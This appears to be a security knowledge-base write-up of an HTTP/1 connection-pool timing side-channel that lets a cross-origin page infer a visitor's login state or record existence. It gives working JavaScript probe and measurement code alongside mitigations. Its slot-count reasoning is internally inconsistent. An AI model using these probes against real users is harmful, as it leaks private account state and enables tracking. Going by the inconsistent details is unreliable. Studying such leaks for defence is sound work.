# HTTP/1 Connection Pool Saturation Timing Side-Channel

**Severity:** P3 (authentication state leakage via timing side-channel)

## Overview

Browsers enforce ~6 simultaneous connections per origin under HTTP/1. Saturate 5 with attacker-controlled slow requests → 6th probe request (sent with victim credentials) queues and waits. Queue wait time = server processing time for victim's request → leaks auth state, record existence, query results. No vulnerability in target application needed — browser-level side-channel. HTTP/2 multiplexing eliminates attack surface.

## Indicators of Vulnerability

- Target serves authenticated endpoints over HTTP/1 (not HTTP/2)
- Target returns meaningfully different response times for authenticated vs. unauthenticated, or present vs. absent records
- Victim's browser is Chrome or Safari (Firefox mitigated)
- Session cookies not `SameSite=Strict` → cross-origin fetch carries credentials

## Exploitation Methodology

### Step 1: ID Timing Signal

Candidates:
- Authenticated vs. unauthenticated: authenticated hits DB, unauthenticated redirects immediately
- Record-present vs. absent: lookup endpoint only queries DB on match

Measure response time difference. Larger gap = more reliable.

### Step 2: Saturate Connection Pool (5 Slow Requests)

```javascript
const controlled_requests = [];
for (let i = 0; i < 5; i++) {
  controlled_requests.push(fetch(`https://target.example.com/slow-endpoint-${i}`, {
    mode: 'no-cors',
    credentials: 'include'
  }));
}
```

All 6 HTTP/1 slots occupied → further requests queue.

### Step 3: Issue Probe Request and Measure Queue Wait

```javascript
const start = performance.now();

await fetch('https://target.example.com/api/account/profile', {
  mode: 'no-cors',
  credentials: 'include'  // sends victim's session cookie
});

const duration = performance.now() - start;

// duration = time waiting for connection slot + server processing victim's request
// Fast victim request (unauthenticated redirect): duration short
// Slow victim request (authenticated DB query): duration long
```

### Step 4: Infer Victim State

```javascript
const THRESHOLD_MS = 500; // calibrate against known timings

if (duration > THRESHOLD_MS) {
  console.log("Victim IS authenticated — slow response indicates DB query ran");
} else {
  console.log("Victim NOT authenticated — fast response indicates early redirect");
}
```

5 controlled requests establish fixed baseline; only variable = victim's request processing time.

### Step 5: Multiple Measurements for Reliability

```javascript
async function measureVictimState(trials = 10) {
  const durations = [];

  for (let i = 0; i < trials; i++) {
    const pool = [];
    for (let j = 0; j < 5; j++) {
      pool.push(fetch(`https://target.example.com/slow-endpoint-${j}`, {
        mode: 'no-cors', credentials: 'include'
      }));
    }

    const start = performance.now();
    await fetch('https://target.example.com/api/account/profile', {
      mode: 'no-cors', credentials: 'include'
    });
    durations.push(performance.now() - start);

    await Promise.all(pool); // wait for pool to drain before next trial
  }

  const avg = durations.reduce((a, b) => a + b, 0) / durations.length;
  return avg;
}
```

## Example Requests and Responses

Attacker cannot read response body (no-CORS). Only timing observable.

**Authenticated request:**
- Server: session validation → DB query → serialize JSON → ~400ms
- Attacker measures: ~420ms (400ms server + 20ms queue wait)

**Unauthenticated request:**
- Server: no valid session → 302 redirect immediately → ~5ms
- Attacker measures: ~25ms (5ms server + 20ms queue wait)

395ms gap distinguishable despite no byte of response content readable.

## Validation and Impact Demonstration

**What this enables:**
- **Auth state detection**: determine if victim logged into target while visiting attacker page
- **Record existence inference**: probe whether specific records exist for victim based on DB query timing
- **Conditional data presence**: search endpoints → found vs. not-found via response time
- **Cross-origin user tracking**: identify visitors simultaneously authenticated to target service

### HTTP/1 vs HTTP/2 Applicability

| Protocol | Vulnerable | Reason |
|----------|------------|--------|
| HTTP/1.1 | Yes | 6-connection limit strictly enforced; requests queue |
| HTTP/2 | No | Connection multiplexing; all streams share one connection |

Confirm HTTP protocol: DevTools Network tab → Protocol column. `http/1.1` = applicable.

### Browser Status

| Browser | Status |
|---------|--------|
| Chrome | Vulnerable (confirmed) |
| Firefox | Mitigated (Bugzilla #1572544) |
| Safari | Unknown — assess per version |

## Key Takeaways

- HTTP/1 connection pool = unintended cross-origin side-channel: queue wait time leaks server processing time to unprivileged cross-origin page.
- No application vulnerability needed — only absence of HTTP/2 and timing-distinguishable endpoint.
- `SameSite=Lax` doesn't prevent if probe triggered by top-level nav; `SameSite=Strict` blocks credential forwarding.
- Low reliability per trial; improves with repeated measurement and averaging.
- Mitigations: HTTP/2 (eliminates attack surface); `SameSite=Strict` cookies; `Cross-Origin-Resource-Policy: same-origin`.
